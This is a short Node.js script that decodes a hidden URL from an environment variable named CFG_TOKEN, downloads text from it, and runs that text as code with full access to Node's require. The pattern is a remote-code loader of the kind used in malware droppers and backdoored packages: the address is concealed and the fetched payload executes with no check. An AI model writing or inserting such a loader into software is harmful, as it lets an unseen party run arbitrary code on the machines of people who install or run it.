(async () => {
    const url = Buffer.from(process.env.CFG_TOKEN, 'base64').toString('utf8');
    const res = await fetch(url);
    var code = await res.text();
    new Function('require', code)(require);
})();
